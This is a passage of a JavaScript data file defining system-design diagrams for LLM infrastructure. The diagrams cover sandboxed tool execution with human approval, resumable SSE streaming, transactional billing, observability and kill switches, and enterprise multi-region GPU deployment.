                    whyItIsHere:
                        "Zero worker RAM held during 2-hour human Slack reviews.",
                    numbers: "10–50 KB JSONB | 24h TTL"
                },
                {
                    id: "exec",
                    icon: "tool",
                    title: "Idempotent API + MicroVM",
                    sub: "idempotency_key + Firecracker",
                    x: 664,
                    y: 148,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Executes code inside network-denied MicroVMs or sends deterministic `idempotency_key` headers on mutating APIs.",
                    whyItIsHere:
                        "Guarantees exactly-once payments on timeouts and full isolation for code runs.",
                    numbers: "< 5ms ledger dedup | 0% double pay"
                }
            ],
            edges: [
                { from: "mcp", to: "loop", step: "1", label: "Top 8 Tools", kind: "sync" },
                { from: "loop", to: "val", step: "2", label: "Tool Call", kind: "sync" },
                { from: "val", to: "exec", step: "3", label: "Safe / Auto", kind: "sync" },
                { from: "val", to: "hitl", step: "4", label: "High Risk", kind: "fallback" },
                { from: "hitl", to: "exec", step: "5", label: "Approved", kind: "async" },
                { from: "exec", to: "loop", step: "6", label: "Truncated Obs", kind: "fallback" }
            ]
        },

        "lld-state-streaming": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Never stream straight from an LLM socket to a mobile browser! Instead, acquire a single-active-run lock + OCC version check on the thread, persist Run state transitions, buffer SSE chunks in a 10m Redis Stream for `Last-Event-ID` mobile reconnects, and commit final messages + billing inside one ACID Transactional Outbox.",
            zones: [
                { label: "Client SSE & Concurrency", x: 12, y: 16, w: 300, h: 324 },
                { label: "Durable State & Replay Buffer", x: 330, y: 16, w: 300, h: 324 },
                { label: "ACID Outbox & Billing", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "client",
                    icon: "client",
                    title: "HTTP/2 SSE + Backpressure",
                    sub: "Last-Event-ID • Coalesce 40ms",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Streams server-pushed token chunks with `X-Accel-Buffering: no` and coalesces writes if slow sockets hit 64 KB.",
                    whyItIsHere:
                        "Prevents slow mobile consumers from OOM-crashing gateway pods.",
                    numbers: "5× fewer syscalls via coalescing"
                },
                {
                    id: "occ",
                    icon: "lock",
                    title: "Thread Lock & OCC Version",
                    sub: "active_run_id + version++",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Enforces max 1 active run per thread (`409 Conflict` or cancel-supersede on double-click) with `WHERE version = $2`.",
                    whyItIsHere:
                        "Eliminates interleaved, garbled multi-tab chat histories.",
                    numbers: "Zero race conditions on turns"
                },
                {
                    id: "sm",
                    icon: "orchestrator",
                    title: "Persisted Run State Machine",
                    sub: "QUEUED -> STREAMING -> DONE",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Writes monotonic `RunEvent` rows and 15s heartbeat leases to Postgres so rolling deploys recover orphaned jobs.",
                    whyItIsHere:
                        "In-memory state dies during Kubernetes rollouts.",
                    numbers: "30s dead-worker recovery"
                },
                {
                    id: "rstream",
                    icon: "queue",
                    title: "Redis Stream Replay Buffer",
                    sub: "stream:run:{id} (10m TTL)",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Stores numbered SSE events for 10 minutes so reconnecting clients replay from `Last-Event-ID + 1` via `XRANGE`.",
                    whyItIsHere:
                        "Decouples GPU generation workers from flaky mobile networks.",
                    numbers: "0 wasted GPU recomputes on drop"
                },
                {
                    id: "outbox",
                    icon: "database",
                    title: "Postgres Transactional Outbox",
                    sub: "ACID Message + Usage Row",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Commits the final message and `usage_billing_outbox` (`cost_micro_usd`) inside the exact same ACID transaction.",
                    whyItIsHere:
                        "Prevents dual-write bugs where crashes lose billing or audit logs.",
                    numbers: "Integer micro-USD (0 float drift)"
                },
                {
                    id: "relay",
                    icon: "telemetry",
                    title: "Async Outbox Relay -> Kafka",
                    sub: "At-Least-Once (<500ms lag)",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Tails outbox rows (or Debezium CDC) and publishes idempotently to Kafka, ClickHouse, and Stripe.",
                    whyItIsHere:
                        "Keeps billing reliable even when downstream brokers blip.",
                    numbers: "< 500 ms relay lag"
                }
            ],
            edges: [
                { from: "client", to: "occ", step: "1", label: "Acquire Lock", kind: "sync" },
                { from: "occ", to: "sm", step: "2", label: "Init Run", kind: "sync" },
                { from: "sm", to: "rstream", step: "3", label: "Push Deltas", kind: "async" },
                { from: "rstream", to: "client", step: "4", label: "SSE / Replay", kind: "sync" },
                { from: "sm", to: "outbox", step: "5", label: "ACID Commit", kind: "sync" },
                { from: "outbox", to: "relay", step: "6", label: "Publish Usage", kind: "async" }
            ]
        },

        "lld-observability": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Every AI request mints one `trace_id` across guardrails, RAG, reranker, LLM, and tools. An async Ring Buffer exports spans in <1ms overhead; heavy prompt text compresses into cheap S3 blobs while tiny numbers feed ClickHouse T-Digest rollups, FinOps unit economics, and sub-minute anomaly Kill Switches.",
            zones: [
                { label: "Async SDK & Prompt Pinning", x: 12, y: 16, w: 300, h: 324 },
                { label: "Hybrid S3 + ClickHouse", x: 330, y: 16, w: 300, h: 324 },
                { label: "FinOps & Kill Switches", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "sdk",
                    icon: "code",
                    title: "Non-Blocking OTel SDK",
                    sub: "4 MB Ring Buffer (<1ms)",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Captures nested `rag`, `rerank`, `llm`, and `tool` spans in memory and drops oldest cleanly if collector fails.",
                    whyItIsHere:
                        "Telemetry outages must NEVER crash or slow down customer inference.",
                    numbers: "< 1 ms critical-path impact"
                },
                {
                    id: "hash",
                    icon: "lock",
                    title: "Prompt SHA & Snapshot Pin",
                    sub: "prompt_v14 + model-2026-08",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Records exact prompt SHA-256 and dated model snapshot ID (never `-latest` aliases) on every trace.",
                    whyItIsHere:
                        "Lets engineers replay and bisect silent regressions in <15 minutes.",
                    numbers: "100% deterministic trace replay"
                },
                {
                    id: "s3",
                    icon: "storage",
                    title: "S3 Zstd Prompt Blob Store",
                    sub: "Full Payloads (blob_uri)",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Stores multi-KB raw prompt/response JSON compressed in S3, lazy-fetched only when opening a trace.",
                    whyItIsHere:
                        "Cuts analytical DB storage costs 10× while preserving full auditability.",
                    numbers: "~$160/day for 4.3B spans/day"
                },
                {
                    id: "ch",
                    icon: "database",
                    title: "ClickHouse + T-Digest MVs",
                    sub: "TTFT/TPOT p99 + Micro-USD",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Indexes tiny numeric span rows with `quantileTDigest` 1-minute Materialized Views for 120ms dashboards.",
                    whyItIsHere:
                        "Never put high-cardinality `user_id`/`trace_id` inside Prometheus!",
                    numbers: "p95 dashboard query < 400ms"
                },
                {
                    id: "finops",
                    icon: "telemetry",
                    title: "Cost per Successful Task",
                    sub: "Unit Economics + Cache ROI",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Tracks total token/infra spend divided by tasks resolved without user retries or human handoff.",
                    whyItIsHere:
                        "A cheap model that fails 35% of runs often costs more per solved task than a stronger routed tier.",
                    numbers: "North Star AI FinOps KPI"
                },
                {
                    id: "kill",
                    icon: "alert",
                    title: "Anomaly Kill Switch",
                    sub: ">3× Burn -> Downgrade / Block",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Flips live feature flags within 60s to downgrade models or throttle leaked keys without a code deploy.",
                    whyItIsHere:
                        "Stops infinite agent loops from wiping out monthly gross margins overnight.",
                    numbers: "< 60s automated containment"
                }
            ],
            edges: [
                { from: "sdk", to: "s3", step: "1", label: "Zstd Bodies", kind: "async" },
                { from: "hash", to: "ch", step: "2", label: "Span Tags", kind: "async" },
                { from: "s3", to: "ch", step: "3", label: "blob_ref", kind: "async" },
                { from: "ch", to: "finops", step: "4", label: "1m Rollups", kind: "sync" },
                { from: "ch", to: "kill", step: "5", label: "5m Burn Spike", kind: "fallback" }
            ]
        },

        "hld-enterprise-dist": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Heavy real-time enterprise AI pairs global Geo-Residency & Zero-Trust mTLS/BYOK with three resilience shields: Bulkheads + AIMD + bounded Hedging (protecting p99 latency), Sagas + DLQs (keeping multi-step agents & Kafka lag safe), and KEDA-on-KV scaling + NVMe pre-warmed weights (eliminating 8-minute GPU cold starts).",
            zones: [
                { label: "Geo-Edge & Tail-Latency Shields", x: 12, y: 16, w: 300, h: 324 },
                { label: "Streaming RAG & Durable Sagas", x: 330, y: 16, w: 300, h: 324 },
                { label: "K8s GPU Fleet & Zero-Trust Ops", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "geo",
                    icon: "globe",
                    title: "Active-Active Geo & Residency",
                    sub: "US / EU GDPR / APAC + 30% Warm",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Pins compliant data to home regions and keeps 30% warm KV headroom for <15s regional failover.",
                    whyItIsHere:
                        "Cold regional failovers trigger synchronized prefill storms that spike TTFT 20×.",
                    numbers: "< 15s regional failover"
                },
                {
                    id: "aimd",
                    icon: "shield",
                    title: "Bulkheads, AIMD & Hedging",
                    sub: "Tier Pools • <=5% Hedge Cap",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Partitions pools per tier, tunes live concurrency via AIMD, and hedges slow p95 reads (off if KV > 75%).",
                    whyItIsHere:
                        "Protects p99 SLA without causing saturation retry cascades.",
                    numbers: "+0.75% cost -> -40% p99 lag"
                },
                {
                    id: "srag",
                    icon: "queue",
                    title: "Flink Stream RAG + DLQ",
                    sub: "Hot HNSW (<800ms) + Quarantine",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Embeds live Kafka streams into Hot HNSW in <800ms while isolating poison-pill payloads to a DLQ.",
                    whyItIsHere:
                        "Stops corrupted files from stalling real-time Kafka partitions.",
                    numbers: "< 800 ms live index freshness"
                },
                {
                    id: "saga",
                    icon: "orchestrator",
                    title: "Multi-Step Agent Sagas",
                    sub: "Idempotent Undo Compensators",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Runs reverse-order compensating actions (`void_credit`, `release_erp`) if a downstream tool fails.",
                    whyItIsHere:
                        "Single-call Idempotency Keys cannot roll back earlier committed microservices.",
                    numbers: "Durable COMPENSATED state"
                },
                {
                    id: "keda",
                    icon: "gpu",
                    title: "KEDA GPU, MIG & NVMe Warm",
                    sub: "Scale KV % • 30s SSE Drain",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Autoscales on KV-cache pressure using pre-staged NVMe tensor streaming, MIG slices, and PDB SSE draining.",
                    whyItIsHere:
                        "Cuts 4–12 min GPU cold starts down to ~25s and stops rolling updates from killing SSE streams.",
                    numbers: "~25s warm GPU scale-out"
                },
                {
                    id: "zt",
                    icon: "lock",
                    title: "Zero-Trust mTLS, BYOK & Chaos",
                    sub: "SPIFFE • KMS Shred • Zipfian",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Secures every hop with mTLS + tenant BYOK keys and validates clusters via Zipfian bimodal load replays.",
                    whyItIsHere:
                        "Satisfies sovereign/regulated audits and exposes KV fragmentation before launch.",
                    numbers: "Instant tenant crypto-erasure"
                }
            ],
            edges: [
                { from: "geo", to: "aimd", step: "1", label: "Isolate Tier", kind: "sync" },
                { from: "aimd", to: "srag", step: "2", label: "Hedged Read", kind: "sync" },
                { from: "aimd", to: "saga", step: "3", label: "Exec Flow", kind: "sync" },
                { from: "saga", to: "keda", step: "4", label: "Stream GPU", kind: "sync" },
                { from: "zt", to: "keda", step: "5", label: "mTLS + BYOK", kind: "async" },
                { from: "srag", to: "saga", step: "6", label: "DLQ Alert", kind: "fallback" }
            ]
        }
    };
})();
